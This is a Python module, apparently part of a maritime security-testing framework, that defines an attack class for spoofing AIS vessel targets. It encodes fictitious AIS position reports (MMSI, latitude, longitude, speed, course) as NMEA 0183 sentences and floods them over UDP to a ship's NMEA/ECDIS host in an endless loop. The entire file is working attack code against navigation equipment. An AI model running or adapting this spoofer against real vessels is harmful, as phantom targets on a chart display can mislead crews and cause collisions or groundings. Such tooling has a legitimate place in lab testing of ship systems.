import asyncio
import socket
from attacks import Attack, AttackNumberParameter
from settings import NMEA_HOST, NMEA_PORT, LISTEN_INTERFACE
from pyais.encode import encode_dict

class SpoofAISAggress(Attack):
  def __init__(self):
    super().__init__(
      'spoof_ais', 
      'Spoof AIS Target', 
      'Injects fictitious AIS position messages with precise floating-point coordinates to simulate a target on the ECDIS', 
      [
        AttackNumberParameter('mmsi', 'MMSI of the spoofed vessel', True, min=100000000, max=999999999, default=123456789, step=1),
        AttackNumberParameter('lat', 'Latitude to inject', True, min=-90, max=90, default=45.5088, step=0.0001),
        AttackNumberParameter('lon', 'Longitude to inject', True, min=-180, max=180, default=-73.5878, step=0.0001),
        AttackNumberParameter('sog', 'Speed Over Ground (knots)', default=10.0, min=0, max=102.2, step=0.1),
        AttackNumberParameter('cog', 'Course Over Ground (degrees)', default=90.0, min=0, max=359.9, step=0.1),
        AttackNumberParameter('injection_hz', 'Frequency of the packets injection', default=1.0, min=0.1, max=10.0),
      ]
    )

  async def run(self, mmsi: float, lat: float, lon: float, sog: float = 10.0, cog: float = 90.0, injection_hz: float = 1.0):
    loop = asyncio.get_running_loop()
    interval = 1.0 / injection_hz
    mmsi_str = str(int(mmsi))
    
    with socket.socket(socket.AF_INET, socket.SOCK_DGRAM, socket.IPPROTO_UDP) as sock:
      sock.setblocking(False)
      sock.bind((LISTEN_INTERFACE, 0))
      
      while True:
        # Création d'un dictionnaire de données AIS dynamique avec les valeurs flottantes précises
        data = {
            "type": 1,
            "mmsi": mmsi_str,
            "lat": float(lat),
            "lon": float(lon),
            "speed": float(sog),
            "course": float(cog),
        }
        
        try:
            # Encodage de la trame au format NMEA 0183 (ex: !AIVDM...) via pyais
            sentences = encode_dict(data, radio_channel="A", talker_id="AIVDM")
            if sentences:
                nmea_sentence = sentences[0]
                sentence_bytes = (nmea_sentence + "\r\n").encode('ascii')
                
                # Envoi UDP vers la cible NMEA/ECDIS
                await loop.sock_sendto(sock, sentence_bytes, (NMEA_HOST.exploded, NMEA_PORT))
                self.logger.debug(f"Injected dynamic AIS for MMSI {mmsi_str} at ({lat}, {lon})")
        except Exception as e:
            self.logger.error(f"Error encoding AIS packet: {e}")
            
        await asyncio.sleep(interval)